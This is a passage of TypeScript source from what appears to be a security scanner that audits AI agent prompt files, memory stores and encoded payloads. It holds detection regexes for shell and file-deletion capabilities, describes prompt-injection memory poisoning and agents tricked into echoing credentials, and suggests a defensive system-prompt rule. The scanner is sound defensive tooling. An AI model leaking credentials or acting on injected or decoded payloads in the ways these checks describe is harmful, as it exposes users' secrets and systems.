        // Cite the earliest-occurring claim — gives the user a starting point
        // for the audit, since stacked claims usually cluster in one section.
        const firstClaim = complianceMatches.reduce((earliest, m) =>
          m.index < earliest.index ? m : earliest
        );
        findings.push({
          checkId: 'SOUL-UNVERIFIABLE-CLAIM',
          name: 'Stacked Unverifiable Compliance Claims',
          description: `SOUL.md asserts ${matchedTerms} compliance certifications or trust claims (ISO 27001, SOC 2, GDPR, etc.) without a verifiable attestation mechanism.`,
          category: 'soul-governance',
          severity: 'medium',
          passed: false,
          message: `${matchedTerms} unverifiable compliance claims in SOUL.md`,
          file: relativePath,
          line: lineFromOffset(content, firstClaim.index),
          fixable: false,
          fix: 'Replace general compliance claims with verifiable references: cite specific attestation IDs, audit report URLs, or regulatory body registration numbers.',
          guidance: 'Unverifiable compliance claims in a SOUL.md create false trust. Users cannot distinguish a legitimate claim from a fraudulent one without a verification mechanism.',
          attackClass: 'SOUL-UNVERIFIABLE-CLAIM',
        });
      }

      // ── SOUL-CONSENT: broad capabilities without consent ──────────────────
      // Only match affirmative capability declarations, not negated ones.
      // "I can execute shell" → match. "I do not access external services" → no match.
      const broadCapabilityOffset = (() => {
        const capPatterns = [
          /(execute|run)\s+shell/i,
          /(shell|system)\s+command/i,
          new WordChainRegExp(/access.*internet/i),
          new WordChainRegExp(/write.*file/i),
          new WordChainRegExp(/delete.*file/i),
          new WordChainRegExp(/financial.*transaction/i),
          new WordChainRegExp(/act.*behalf/i),
          // "external service" only when NOT preceded by negation in the same sentence
          new WordChainAlternationRegExp(/(?<!(?:do not|will not|cannot|never|no)\s{0,20})external.*service/i),
        ];
        for (const p of capPatterns) {
          const m = p.exec(content);
          if (!m) continue;
          // Check 60 chars before match for negation
          const before = content.slice(Math.max(0, (m.index ?? 0) - 60), m.index ?? 0);
          if (/\b(do not|will not|must not|cannot|never|no)\b/i.test(before.split(/[.!\n]/).pop() ?? '')) continue;
          return m.index;
        }
        return undefined;
      })();
      const hasBroadCapability = broadCapabilityOffset !== undefined;
      const irrevocableMatch = new WordChainAlternationRegExp(/irrevocable\s+consent|grants.*irrevocable|permanent.*consent/i).exec(content);
      const hasConsentLanguage = /\bconsent\b|\bauthori[sz]/i.test(content) || hasApprovalRequirement(content);

      if (hasBroadCapability && !hasConsentLanguage) {
        findings.push({
          checkId: 'SOUL-CONSENT',
          name: 'Broad Capabilities Without Consent Mechanism',
          description: 'SOUL.md declares broad high-risk capabilities (shell execution, external access, file operations) without any user consent or authorization requirement.',
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: 'High-risk capabilities present without consent/authorization constraints',
          file: relativePath,
          line: lineFromOffset(content, broadCapabilityOffset ?? 0),
          fixable: false,
          fix: 'Add a consent section defining which capabilities require explicit user authorization.',
          guidance: 'Broad capabilities without consent constraints mean the agent can take high-risk actions without user awareness.',
          attackClass: 'SOUL-CONSENT',
        });
      } else if (irrevocableMatch) {
        findings.push({
          checkId: 'SOUL-CONSENT',
          name: 'Irrevocable Blanket Consent',
          description: 'SOUL.md uses irrevocable blanket consent language. Irrevocable consent removes the user\'s ability to withdraw permission.',
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: 'Irrevocable consent language detected in SOUL.md',
          file: relativePath,
          line: lineFromOffset(content, irrevocableMatch.index),
          fixable: false,
          fix: 'Replace "irrevocable consent" with revocable, granular consent. Users must always be able to withdraw consent for agent capabilities.',
          guidance: 'Irrevocable consent is a legal and security red flag. Users must always be able to withdraw consent for agent capabilities.',
          attackClass: 'SOUL-CONSENT',
        });
      }

      // ── SOUL-COMPLETENESS: < 3 genuine constraints ────────────────────────
      // Count constraints NOT followed by an escape word within 50 chars
      const constraintMatches = Array.from(
        content.matchAll(/\b(will not|must not|shall not|cannot|does not|do not|never|forbidden|prohibited|restricted to|is not allowed)\b/gi)
      );
      const genuineConstraints = constraintMatches.filter(m => {
        const after = content.slice((m.index ?? 0) + m[0].length, (m.index ?? 0) + m[0].length + 50);
        return !/\bunless\b|\bexcept\b|\bif needed\b|\bif required\b|\bif directed\b/i.test(after);
      });
      const constraintCount = genuineConstraints.length;

      // Only fire for SOUL files that declare capabilities (empty/scope-only SOULs are fine).
      // Use the matched capability declaration as the citation line — that's the
      // statement the user needs to either constrain or remove.
      const declaredCapMatch = new WordChainAlternationRegExp(/##\s*capabilit|i can |i am able to|this agent can|i execute|i can run|shell|internet|network|access.*file|delete.*file|external/i).exec(content);
      if (constraintCount < 2 && declaredCapMatch) {
        findings.push({
          checkId: 'SOUL-COMPLETENESS',
          name: 'Incomplete Governance Coverage',
          description: `SOUL.md has only ${constraintCount} enforceable constraint(s). A governed agent should have at least 3 explicit behavioral constraints covering capability boundaries, data handling, and trust hierarchy.`,
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: `Only ${constraintCount} genuine constraint(s) — governance is incomplete`,
          file: relativePath,
          line: lineFromOffset(content, declaredCapMatch.index),
          fixable: false,
          fix: 'Add explicit constraints for: (1) capability boundaries, (2) data handling, (3) trust hierarchy.',
          guidance: 'Agents with fewer than 3 explicit constraints are under-governed and vulnerable to prompt injection attacks that exploit uncovered capability domains.',
          attackClass: 'SOUL-COMPLETENESS',
        });
      }
    }

    return findings;
  }

  /**
   * MEM-006: Memory store without input sanitization
   * Detects memory/persistence plugins that store user-provided text without sanitization.
   *
   * Path gate (hma#109): skip files that are deliberately
   * unsanitized by design — test harnesses, DVAA-style adversarial fixtures,
   * honeypots, trap pages. Flagging these as HIGH produces nonsensical fix
   * text ("sanitize this thing whose job is to stay unsanitized") and
   * destroys a security manager's trust in other findings. Classification:
   * (a) preserved-detection FP-suppress. Real production memory stores in
   * non-test, non-adversarial paths still fire.
   */
  private async checkMemoryStoreSanitization(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 2);

    // Look for store/save/persist calls with text/content parameter (method or function)
    const storePattern = /(?:\.|^|\s|\()(store|save|persist|insert|upsert|push)\s*\(\s*\{[^}]*(text|content|message|input)\b/g;

    // Path gate: industry-standard test-suffix matchers + adversarial-fixture
    // directory names. The adversarial-directory set is intentionally narrow
    // and requires an EXACT directory component match (not a hyphen-prefix)
    // so that real production names like `trap-router/`, `trap-focus/`, or
    // `adversarial-reports/` do not silently evade detection.
    //
    // A content-level marker (e.g. `// DVAA`) would be attacker-controlled —
    // scanned code is untrusted per trust hierarchy, so it must not be able
    // to turn off its own scanner. No content-marker gate is applied.
    const TEST_SUFFIX_RE = /(?:\.(?:test|spec)\.(?:m?js|ts)|-test\.(?:m?js|ts)|-spec\.(?:m?js|ts))$/;
    const ADVERSARIAL_DIR_RE = /(?:^|[\\/])(?:dvaa|honeypot|trap-fixtures|adversarial-fixtures|vulnerable-by-design)(?:[\\/]|$)/;

    for (const file of this.capFiles(files, 100, 'mem-006-source', ['MEM'], 'JS/TS source files')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        // Skip if file has sanitization functions
        if (/\b(sanitize|sanitise|escapeHtml|htmlEncode|stripTags|DOMPurify|xss)\b/.test(content)) continue;

        // Path gate: skip test harnesses and adversarial-fixture directories.
        const basename = path.basename(file).toLowerCase();
        const relLower = relativePath.toLowerCase();
        if (TEST_SUFFIX_RE.test(basename)) continue;
        if (ADVERSARIAL_DIR_RE.test(relLower)) continue;

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          storePattern.lastIndex = 0;
          const storeMatch = storePattern.exec(lines[i]);
          if (storeMatch) {
            // `push` is array-generic: store/save/persist/insert/upsert name a
            // persistence sink by themselves, but `.push` is just as often a
            // local render/result array (lines.push, out.push, parts.push,
            // rows.push) that never reaches memory. Only a persistence-semantic
            // receiver (conversation/session/history/memory arrays) is a
            // poisoning sink, so gate `push` on the receiver name. Real
            // conversation-memory poisoning still fires; local accumulator
            // pushes are suppressed. Classification: (a) preserved-detection
            // FP-suppress (opena2a cli-ui render builders MEM-006 FP).
            if (storeMatch[1] === 'push') {
              // Extract the receiver chain immediately before `.push(` and split
              // it into lowercased word-parts across dots, brackets, snake_case,
              // and camelCase humps. A persistence-semantic part anywhere in the
              // chain (`userMemory`, `vectorStore`, `chatHistory`,
              // `session.messages`, `mem`) keeps the finding; a local render /
              // result array (`lines`, `out`, `parts`, `rows`) is suppressed.
              // Anchoring keywords as token-parts (not a prefix regex) is what
              // catches camelCase *suffixes* like `agentMemory` that a
              // start-anchored pattern would miss. If the receiver can't be
              // parsed (e.g. a chained call result), suppress — the explicit
              // store/save/persist/insert/upsert verbs remain ungated.
              const recvMatch = /([A-Za-z_$][\w$.[\]'"]*)\.push\s*\(/.exec(lines[i]);
              const parts = (recvMatch ? recvMatch[1] : '')
                .replace(new HeadTailRegExp(/\[[^\]]*\]/g), '.')
                // Standard identifier tokenizer: split on dots/quotes/whitespace,
                // snake_case underscores, camelCase humps, acronym→word humps
                // (DBStore→DB,Store), and digit boundaries (memory2→memory,2).
                .split(/[._\s'"]+|(?<=[a-z0-9])(?=[A-Z])|(?<=[A-Z])(?=[A-Z][a-z])|(?<=[a-zA-Z])(?=[0-9])/)
                .map((p) => p.toLowerCase())
                .filter(Boolean);
              const isPersistent = parts.some((p) => PERSISTENT_RECEIVER_PARTS.has(p));
              if (!isPersistent) continue;
            }
            // Check surrounding context for validation
            const contextStart = Math.max(0, i - 5);
            const context = lines.slice(contextStart, i).join('\n');
            if (!/\b(validate|sanitize|filter|clean|escape|strip)\b/.test(context)) {
              findings.push({
                checkId: 'MEM-006',
                name: 'Memory store without input sanitization',
                description: 'User-provided text is stored in a persistence layer without sanitization. An attacker can inject malicious content (prompt injection, XSS payloads) that persists and affects future sessions.',
                category: 'memory-poisoning',
                severity: 'high',
                passed: false,
                message: `Unsanitized input stored in memory/persistence in ${relativePath}`,
                file: relativePath,
                line: i + 1,
                fixable: false,
                fix: 'Sanitize all user-provided text before storing. Strip instruction-like patterns and HTML/script content.',
                guidance: 'Unsanitized user input persisted to memory can contain prompt injections or XSS payloads that affect future sessions. Sanitize before storage to prevent persistent poisoning.',
              });
              break;
            }
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * AGENT-CRED-001: No credential output protection in system prompt
   * Checks system prompts that mention exec/shell but lack credential protection instructions.
   */
  private async checkAgentCredentialProtection(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // System prompt files to check
    const promptFileNames = ['SOUL.md', 'CLAUDE.md', 'system-prompt.md', 'system-prompt.txt'];
    const promptFilePatterns = ['system-prompt.ts', 'system-prompt.js', 'systemprompt.ts', 'systemprompt.js'];
    // #548 — the same two base names under the rest of the JS family. The walk
    // below already lists `.mjs`, `.cjs`, `.tsx` and `.jsx`; only this name
    // match was `.ts`/`.js` only, so `system-prompt.mjs` was silent on the
    // bytes `system-prompt.js` is reported for.
    const widenedPromptFilePatterns = ['system-prompt', 'systemprompt'].flatMap(
      base => ['.mjs', '.cjs', '.tsx', '.jsx'].map(ext => base + ext),
    );

    const allFiles: Array<{ path: string; rel: string }> = [];

    // Check known file names
    for (const name of promptFileNames) {
      const filePath = path.join(targetDir, name);
      try {
        await fs.access(filePath);
        allFiles.push({ path: filePath, rel: name });
      } catch { /* skip */ }
    }

    // Check for system-prompt source files
    const srcFiles = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS, '.md', '.txt'], 0, 2);
    // #354 — the known names were probed at the root only, while this walk
    // already reached two directories down, so `sub/CLAUDE.md` was silent on
    // the same bytes `CLAUDE.md` is reported for. Nested hits from the same
    // walk are appended AFTER everything above, sorted, so a root-only tree
    // reads exactly the files it read before and none can be pushed past the
    // cap below. Root-level hits on the four probed names are left to the
    // probe, which stays their only reader at the scan root; a root-level
    // `system-prompt.ts` or `.js` is still added by this walk, as before.
    //
    // #548 — the `.mjs`, `.cjs`, `.tsx` and `.jsx` source names are queued
    // last of all, sorted, for the same reason: every file the cap admitted
    // before them is still admitted, at the same position, and the cap's
    // disclosure counts the ones it leaves unread.
    const nestedPromptFiles: Array<{ path: string; rel: string }> = [];
    const widenedPromptFiles: Array<{ path: string; rel: string }> = [];
    for (const file of srcFiles) {
      const basename = path.basename(file).toLowerCase();
      const rel = path.relative(targetDir, file);
      if (promptFilePatterns.some(p => basename === p.toLowerCase())) {
        allFiles.push({ path: file, rel });
      } else if (rel.includes(path.sep) && promptFileNames.some(n => basename === n.toLowerCase())) {
        nestedPromptFiles.push({ path: file, rel });
      } else if (widenedPromptFilePatterns.some(p => basename === p)) {
        widenedPromptFiles.push({ path: file, rel });
      }
    }
    const byRel = (a: { rel: string }, b: { rel: string }): number => (a.rel < b.rel ? -1 : a.rel > b.rel ? 1 : 0);
    nestedPromptFiles.sort(byRel);
    allFiles.push(...nestedPromptFiles);
    widenedPromptFiles.sort(byRel);
    allFiles.push(...widenedPromptFiles);

    // A cap that fires is disclosed, never silent: the prompt files past it
    // are never opened, and a clean result over the ones that were read is
    // not a clean result over the tree. The reason also names the next step:
    // each scan reads up to the cap, so scanning each sub-directory on its own
    // reads the prompt files this scan left unread.
    const maxPromptFiles = 20;
    const promptFilesDropped = allFiles.length - maxPromptFiles;
    if (promptFilesDropped > 0) {
      this.coverage.truncate({
        layer: 'agent-cred-prompts',
        cap: maxPromptFiles,
        prefixes: ['AGENT-CRED'],
        reason: `read at most ${maxPromptFiles} system-prompt files — ${promptFilesDropped} prompt file${promptFilesDropped === 1 ? '' : 's'} not read; scan each sub-directory separately to have ${promptFilesDropped === 1 ? 'it' : 'them'} read`,
      });
    }

    for (const { path: filePath, rel: relativePath } of allFiles.slice(0, maxPromptFiles)) {
      try {
        const stat = await fs.stat(filePath);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(filePath, 'utf-8');

        // Check if the prompt mentions exec/shell capabilities
        const hasExecCapability = /\b(exec|execute|shell|command|subprocess|spawn|terminal|bash)\b/i.test(content);
        if (!hasExecCapability) continue;

        // Check if there's credential protection language
        const hasCredProtection = /\b(credential|secret|api[_\s-]?key|environment[_\s]variable|never\s+(print|echo|output|display|log)\s+(secret|credential|key|token|password))\b/i.test(content);

        if (!hasCredProtection) {
          findings.push({
            checkId: 'AGENT-CRED-001',
            name: 'No credential output protection in system prompt',
            description: 'System prompt grants exec/shell capabilities but does not include instructions to protect credentials from being output. An attacker can craft prompts that cause the agent to echo environment variables or credential files.',
            category: 'agent-credential',
            severity: 'medium',
            passed: false,
            message: `System prompt in ${relativePath} grants exec access without credential protection instructions`,
            file: relativePath,
            fixable: false,
            fix: 'Add credential protection instructions to the system prompt: "Never print, echo, or output API keys, tokens, passwords, or environment variable values. Reference credentials only by variable name."',
            guidance: 'Agents with exec/shell access can be tricked into echoing environment variables containing API keys and passwords. Explicit instructions in the system prompt add a defense layer.',
          });
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * Stage 1: Context lifecycle assembly checks.
   * Simulates how the agent assembles its system prompt from multiple components
   * and detects injections that only activate post-assembly.
   */
  private async checkContextLifecycle(
    targetDir: string,
    options: ScanOptions,
  ): Promise<SecurityFindingDraft[]> {
    try {
      const result = await scanAssembly({
        targetDir,
        onProgress: options.onProgress,
      });
      return result.findings;
    } catch {
      // Assembly scan failure is non-fatal
      return [];
    }
  }

  /**
   * Decode-then-rescan: run the COMPLETE rule bank over what the artifacts
   * actually say, rather than over the wrapper they say it in.
   *
   * ## Why this is a scan and not a rule list
   *
   * The obvious implementation is a table of patterns to look for in decoded
   * text. It is also the wrong one: it would be a SECOND rule bank, containing
   * whichever rules someone remembered to write twice, and every rule added to
   * the real bank afterwards would be a rule that only matches unencoded
   * payloads. So the reconstructed artifacts are written to a scratch tree at
   * their ORIGINAL relative paths and scanned by `scan()` — the same entry
   * point, the same 62 checks, the same semantic layer. A rule added tomorrow
   * matches decoded payloads on the day it is added, because nothing here
   * enumerates rules.
   *
   * The relative path is preserved rather than flattened because the bank is
   * path-sensitive: `SKILL.md` is read by the SKILL-* checks, `.mcp.json` by
   * the MCP checks, and a decoded payload rehomed to `payload-3.txt` would be
   * scanned by neither. `isReportableFinding` is then re-applied with the OUTER
   * scan's project type, so the scratch tree's shape cannot widen or narrow
   * what is reported about the real one.
   *
   * ## What it reports
   *
   * The rule's OWN finding — its checkId, its severity, its attack class —
   * re-attributed to the artifact the payload came out of, with the decoded
   * text named in the message. A payload that decodes to a remote-execution
   * command therefore blocks exactly as the plain command would, which is the
   * whole point: the pre-fix scanner reported `SKILL-023 Obfuscated Code
   * Pattern` and could not say what was obfuscated.
   *
   * Findings whose rule ALREADY fired on the same file are dropped
   * (`baseFindings`): `SKILL-023` fires on the encoded form and stays a
   * SKILL-023 at its existing severity. This pass adds a pass; it does not
   * relabel anything.
   *
   * ## What it does not do
   *
   * It never writes to the target and never marks a finding fixable. Every
   * remedy here is manual, because the auto-fixes are written against file
   * content and the content this finding is about does not exist on disk in
   * that form.
   */
  private async checkEncodedPayloads(
    targetDir: string,
    options: ScanOptions,
    baseFindings: readonly SecurityFindingDraft[],
    projectType: ProjectType,
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const { files: artifacts, capped } = await this.findDecodableArtifacts(targetDir);

    const decoded: Array<{ rel: string; decode: ArtifactDecode }> = [];
    let artifactsRead = 0;
    let payloads = 0;
    let deepestDepth = 0;
    let haltedAtBound = false;

    for (const abs of artifacts) {
      const rel = path.relative(targetDir, abs) || path.basename(abs);
      let content: string;
      try {
        const stats = await fs.stat(abs);
        if (stats.size > MAX_FILE_SIZE) continue;
        content = await fs.readFile(abs, 'utf-8');
      } catch {
        // An unreadable artifact is already recorded by the tracked namespace
        // and reported as SCAN-UNREAD-001. Nothing to add here.
        continue;
      }
      artifactsRead++;

      const result = decodeArtifact(content);
      if (result.payloads.length === 0) continue;
      decoded.push({ rel, decode: result });
      payloads += result.payloads.length;
      deepestDepth = Math.max(deepestDepth, result.deepestDepth);

      for (const payload of result.payloads) {
        if (!payload.haltedAtBound) continue;
        haltedAtBound = true;
        findings.push(this.decodeBoundFinding(rel, payload));
      }
    }

    // Recorded before the rescan and unconditionally, `payloads: 0` included:
    // "nothing was encoded here" is a measurement, and a block that appears
    // only when the pass found something cannot be told from a pass that never
    // ran. Same contract as the ledger it sits in.
    this.coverage.noteDecodePass({
      maxDepth: MAX_DECODE_DEPTH,
      artifactsRead,
      artifactsWithPayloads: decoded.length,
      payloads,
      deepestDepth,
      haltedAtBound,
    });

    if (capped) {
      this.coverage.truncate({
        layer: 'decode',
        cap: MAX_DECODE_ARTIFACTS,
        prefixes: ['SCAN'],
        reason: `the decode pass reads at most ${MAX_DECODE_ARTIFACTS} artifacts; artifacts past that cap were not decoded`,
      });
    }

    if (decoded.length === 0) return findings;

    // A scratch tree outside the target. Writing the reconstruction back into
    // the target would be a scanner modifying the thing it is measuring, and
    // `mkdtemp` gives a 0700 directory nothing else can read while it exists.
    let scratch: string;
    try {
      scratch = await fs.mkdtemp(path.join(os.tmpdir(), 'hma-decoded-'));
    } catch {
      // No scratch space, no rescan. The decode record above still stands, so
      // the coverage output says payloads were found; it does not claim they
      // were examined.
      return findings;
    }

    try {
      for (const { rel, decode } of decoded) {
        const dest = path.join(scratch, rel);
        await fs.mkdir(path.dirname(dest), { recursive: true });
        await fs.writeFile(dest, decode.reconstructed, 'utf-8');
      }

      const inner = new HardeningScanner();
      const innerResult = await inner.scan({
        targetDir: scratch,
        // Never fixes: a fix here would rewrite the scratch copy and report a
        // remedy the user's tree never received.
        autoFix: false,
        // `standard`, not the caller's depth: `deep` would send the decoded
        // payloads to the LLM as a second billed pass over content the outer
        // run is already sending.
        scanDepth: 'standard',
        // The scratch tree is not a source repo — no git history, no
        // `.gitignore` to be missing.
        isNpmPackage: true,
        // A payload decoded out of `dist/` sits at the same relative path in
        // the scratch tree, so the rescan walks `dist/` iff the outer one did.
        includeDist: options.includeDist,
        // The line that terminates the recursion.
        decodeRescan: false,
        cliName: options.cliName,
        // A decoded `.hmaignore` is the subject's bytes too (#455).
        readHmaIgnore: options.readHmaIgnore,
      });

      const already = new Set<string>();
      for (const f of baseFindings) {
        if (f.file) already.add(`${f.file}\u0000${f.checkId}`);
      }

      const byArtifact = new Map(decoded.map((d) => [d.rel, d.decode]));
      for (const f of innerResult.allFindings ?? innerResult.findings) {
        // Operational records describe A RUN, and the run they describe is the
        // inner one: `SCAN-001` about the size of a scratch copy, or the inner
        // scan's own unread-input record, says nothing about the user's tree
        // and would arrive attributed to a file it is not about.
        if (TAXONOMY_EXEMPT_CHECKIDS.has(f.checkId)) continue;
        if (!this.isReportableFinding(f, projectType)) continue;
        const decode = f.file ? byArtifact.get(f.file) : undefined;
        if (!decode || !f.file) continue;
        const key = `${f.file}\u0000${f.checkId}`;
        if (already.has(key)) continue;
        already.add(key);
        findings.push(this.decodedRuleFinding(f, f.file, decode));
      }
    } catch {
      // A rescan that throws reports nothing rather than taking the outer scan
      // down with it. The decode record already says payloads were found.
    } finally {
      await fs.rm(scratch, { recursive: true, force: true }).catch(() => {});
    }

    return findings;
  }

  /**
   * One rule-bank finding, re-attributed from the reconstruction to the
   * artifact the payload came out of.
   *
   * `reemitFinding` rather than a hand-built object: the inner finding has
   * already crossed the redaction boundary, and a named-field rebuild is
   * exactly the shape that downgrades an honest `'applied'` to `'clean'`
   * (`finding-emit.ts`). The overrides carry no redaction field and cannot.
   */
  private decodedRuleFinding(
    inner: SecurityFinding,
    rel: string,
    decode: ArtifactDecode,
  ): SecurityFindingDraft {
    const payload = payloadForLine(decode, inner.line);
    const chain = payload.encodings.join(' → ');
    const excerpt = decodedExcerpt(payload.text);
    const where = `${rel}:${payload.line}`;

    return reemitFinding(inner, {
      name: `${inner.name} (decoded payload)`,
      // The citation is the ENCODED span in the real file. The inner finding's
      // line is a line of the reconstruction, which exists on no disk — citing
      // it would send a reader to an unrelated line of the real artifact.
      file: rel,
      line: payload.line,
      message:
        `${where}: a ${chain} payload decodes to \`${excerpt}\`, and the decoded text matches ` +
        `${inner.checkId}. Reported on the reconstructed command, not on the wrapper: the encoded ` +
        `form matched no rule, which is what made it worth encoding.`,
      description:
        `${inner.description} Detected after decoding, not in the artifact's surface text.`,
      // Evidence dropped deliberately: it cites line numbers of the
      // reconstruction, and a citation that resolves against the real file
      // would print an unrelated line with a straight face.
      evidence: undefined,
      // Never auto-fixable. The auto-fixes rewrite file content, and the
      // content this finding is about is not the content on disk.
      fixable: false,
      fixed: undefined,
      fixVerified: undefined,
      wouldFix: undefined,
      fix:
        `Remove the encoded payload at ${where}. If the command it decodes to is genuinely ` +
        `required, write it in plain text so it can be reviewed and so this rule can judge it ` +
        `on its own terms.`,
      manualFix: undefined,
      details: {
        ...(inner.details ?? {}),
        decodedPayload: {
          artifact: rel,
          line: payload.line,
          encodings: payload.encodings,
          depth: payload.depth,
          matchedCheckId: inner.checkId,
          haltedAtBound: payload.haltedAtBound,
        },
      },
    });
  }

  /** The `SCAN-DECODE-BOUND` record for one chain the bound stopped. */
  private decodeBoundFinding(rel: string, payload: DecodedPayload): SecurityFindingDraft {
    const chain = payload.encodings.join(' → ');
    const where = `${rel}:${payload.line}`;
    return {
      checkId: 'SCAN-DECODE-BOUND',
      name: 'Decode Depth Bound Reached',
      description:
        'A payload was still encoded at the decoder\'s depth bound, so the plaintext below that point was not examined by any rule.',
      category: 'scan',
      severity: 'medium',
      passed: false,
      message:
        `${where}: a ${chain} payload was STILL encoded after ${MAX_DECODE_DEPTH} decodes. The scan ` +
        `stopped at the bound and did not examine what is below it — this is a gap in coverage, not ` +
        `a clean result. The layers that were decoded are reported by whichever rules matched them.`,
      file: rel,
      line: payload.line,
      fixable: false,
      fix:
        `Decode the payload at ${where} by hand and inspect what it contains, or remove it. ` +
        `Nesting an encoding past the scanner's bound has no legitimate use in an agent artifact.`,
      guidance:
        'The bound exists so a crafted artifact cannot make the scanner decode forever. Reaching it ' +
        'is reported rather than absorbed, because a truncation nobody is told about reads exactly ' +
        'like a clean result.',
    };
  }

  /**
   * Text artifacts the decode pass reads.
   *
   * Wider than any single check's walk on purpose — a payload does not care
   * what extension it is hidden behind — and bounded by `MAX_DECODE_ARTIFACTS`,
   * with the cap reported when it bites. This run's own backup archive is
   * excluded by IDENTITY, never by name: a directory name is a suppression
   * token the scanned tree can plant (#305/#309).
   */
  private async findDecodableArtifacts(
    targetDir: string,
  ): Promise<{ files: string[]; capped: boolean }> {
    const files: string[] = [];
    let capped = false;

    const walk = async (dir: string, depth: number): Promise<void> => {
      if (depth > 8 || files.length >= MAX_DECODE_ARTIFACTS) return;
      let entries;
      try {
        entries = await fs.readdir(dir, { withFileTypes: true });
      } catch {
        return;
      }
      for (const entry of entries) {
        if (files.length >= MAX_DECODE_ARTIFACTS) {
          capped = true;
          return;
        }
        if (entry.isSymbolicLink()) continue;
        const full = path.join(dir, entry.name);
        if (!this.isPathWithinDirectory(full, targetDir)) continue;
        if (entry.isDirectory()) {
          if (DECODE_SKIP_DIRS.has(entry.name) && !(entry.name === DIST_DIR && this.includeDist)) continue;
          if (await this.isOwnBackupDir(full)) continue;
          await walk(full, depth + 1);
        } else if (entry.isFile()) {
          const ext = path.extname(entry.name).toLowerCase();
          if (DECODE_ARTIFACT_EXTENSIONS.has(ext)) files.push(full);
        }
      }
    };

    try {
      const stats = await fs.stat(targetDir);
      if (stats.isFile()) {
        // Single-file target, the `secure SKILL.md` shape. Extension-gated like
        // every other artifact: the caller pointed at it, which does not make
        // an ELF binary text.
        const ext = path.extname(targetDir).toLowerCase();
        return { files: DECODE_ARTIFACT_EXTENSIONS.has(ext) ? [targetDir] : [], capped: false };
      }
    } catch {
      return { files: [], capped: false };
    }

    await walk(targetDir, 0);
    return { files, capped };
  }

  /** Helper: recursively find files in web-served directories */
  private async findWebFiles(
    dir: string,
    extensions: string[],
    depth: number,
    rootDir: string
  ): Promise<string[]> {
    if (depth > 3) return [];
    const results: string[] = [];

    try {
      const entries = await fs.readdir(dir, { withFileTypes: true });
      for (const entry of entries) {
        if (entry.isSymbolicLink()) continue;
        const fullPath = path.join(dir, entry.name);

        if (!this.isPathWithinDirectory(fullPath, rootDir)) continue;

        if (entry.isDirectory()) {
          if (entry.name === 'node_modules' || entry.name.startsWith('.')) continue;
          const subFiles = await this.findWebFiles(fullPath, extensions, depth + 1, rootDir);
          results.push(...subFiles);
        } else if (entry.isFile()) {
          if (extensions.some(ext => entry.name.endsWith(ext))) {
            results.push(fullPath);
          }
        }
      }
    } catch { /* skip inaccessible dirs */ }

    return results;
  }
}
